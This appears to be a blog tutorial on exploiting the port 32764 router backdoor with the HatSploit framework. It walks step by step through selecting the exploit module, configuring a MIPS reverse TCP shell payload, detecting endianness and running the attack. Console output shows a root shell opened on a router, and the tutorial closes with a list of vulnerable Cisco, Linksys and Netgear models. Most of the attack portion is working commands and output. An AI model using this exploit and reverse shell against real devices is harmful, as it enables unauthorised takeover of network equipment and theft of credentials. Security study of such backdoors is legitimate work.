HatSploit is a powerful framework, so it has a lot of modules for exploiting popular models of routers, and Cisco is not an exclusion. So, I just wrote this article to help understand that HatSploit can be used also for entering IoT devices like Cisco WAP4410N.

A few years ago some security researchers found a critical remote code execution vulnerability that can be reached by sending trigger a request to the backdoor, placed in some popular models of routers.

Backdoor was found in Cisco devices like Cisco WAP4410N and Linksys WAG200G. Also, some brands - Netgear DGN2000, OpenWAG200, and LevelOne WBR3460B are vulnerable. This backdoor is a simple listener on port `32764` that allows disclosure credentials and execute commands on OS level.

HatSploit has few exploits that trigger backdoor and extracts credentials or execute commands leading to payload execution.

* `exploit/linux/generic/32764_code_execution` - Code execution/ Payload execution.
* `exploit/linux/generic/32764_credentials_disclosure` - Credentials disclosure.

## Practising

First, we need to select this module in HatSploit and configure options.

```
(hsf)> use exploit/linux/generic/32764_code_execution
[*] Using default payload linux/mipsbe/shell_reverse_tcp...
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> show options
 
Module Options (exploit/linux/generic/32764_code_execution):
 
    Option     Value                             Required    Description                 
    ------     -----                             --------    -----------                 
    BLINDER    no                                no          Use Blinder.                
    HOST       192.168.1.1                       yes         Remote host.                
    LHOST      0.0.0.0                           yes         Local host to listen on.    
    LPORT      8888                              yes         Local port to listen on.    
    PAYLOAD    linux/mipsbe/shell_reverse_tcp    yes         Payload to use.             
 
 
Payload Options (linux/mipsbe/shell_reverse_tcp):
 
    Option    Value           Required    Description                
    ------    -----           --------    -----------                
    RHOST     192.168.1.95    yes         Remote host to connect.    
    RPORT     8888            yes         Remote port to connect.
 
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

The module has `linux/mipsbe/shell_reverse_tcp` payload pre-configured, so we do not need to set up it manually. Now we need to set our target, for me, it will be my home router - `192.168.2.1`.

Also we need to check target's endian, `little` - means `le` at the end of payload's platform, `big` - means `be` at the and of payload's platform. For example, for platform with `big` endian we use `linux/mipsbe/shell_reverse_tcp`, but for platform with `little` endian we use `linux/mipsle/shell_reverse_tcp`. Pretty easy!

HatSploit's module `exploit/linux/generic/32764_code_execution` has command for this purpose - `get_endian`.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> get_endian 192.168.1.1
[*] Detecting endian...
[i] Endian detected: big
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

So, my router has platform with `big` endian, so I should use `linux/mipsbe/shell_reverse_tcp`.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> set host 192.168.1.1
[i] HOST ==> 192.168.1.1
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> run
 
[*] Exploiting 192.168.1.1...
[*] Sending payload stage (272 bytes)...
[*] Starting TCP listener on port 8888...
[*] Executing payload stage...     
[*] Establishing connection (127.0.0.1:49468 -> 0.0.0.0:8888)...
[+] Shell session 0 opened at 2022-02-21 23:45:33 MSK!
[*] Interacting with session 0...
[i] Type quit to stop interaction.
 
pwd
/
quit
[+] Exploit module completed!
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)>
```

Exploit completed and we got our session.

```
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Architecture    Type     Host           Port    
    --    --------    ------------    ----     ----           ----    
    0     linux       mipsbe          shell    192.168.1.1    8888    
 
(hsf: exploit: TCP 32764 Backdoor Remote Code Execution)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type quit to stop interaction.

ash -i
ash: can't access tty; job control turned off


BusyBox v1.1.0 (2010.04.12-03:58+0000) Built-in shell (ash)
Enter 'help' for a list of built-in commands.

[VAP0 @ wap797356]# ls /
ls /
var
usr
tmp
sbin
root
proc
lost+found
lib
etc
dev
bin
[VAP0 @ wap797356]#
```

## Vulnerable devices

- Linksys WAG120N
- Netgear DG834B V5.01.14
- Netgear DGN2000 1.1.1, 1.1.11.0, 1.3.10.0, 1.3.11.0, 1.3.12.0
- Netgear WPNT834
- OpenWAG200
- Cisco RVS4000 fwv 2.0.3.2 & 1.3.0.5
- Cisco WAP4410N
- Cisco WRVS4400N
- Cisco WRVS4400N
- Diamond DSL642WLG / SerComm IP806Gx v2 TI
- LevelOne WBR3460B
- Linksys RVS4000 Firmware V1.3.3.5
- Linksys WAG120N
- Linksys WAG160n v1 and v2
- Linksys WAG200G
- Linksys WAG320N
- Linksys WAG54G2
- Linksys WAG54GS
- Linksys WRT350N v2 fw 2.00.19
- Linksys WRT300N fw 2.00.17
- Netgear DG834[0, GB, N, PN, GT] version < 5
- Netgear DGN1000
- Netgear DGN1000[B] N150
- Netgear DGN2000B
- Netgear DGN3500
- Netgear DGND3300
- Netgear DGND3300Bv2 fwv 2.1.00.53_1.00.53GR
- Netgear DM111Pv2
- Netgear JNR3210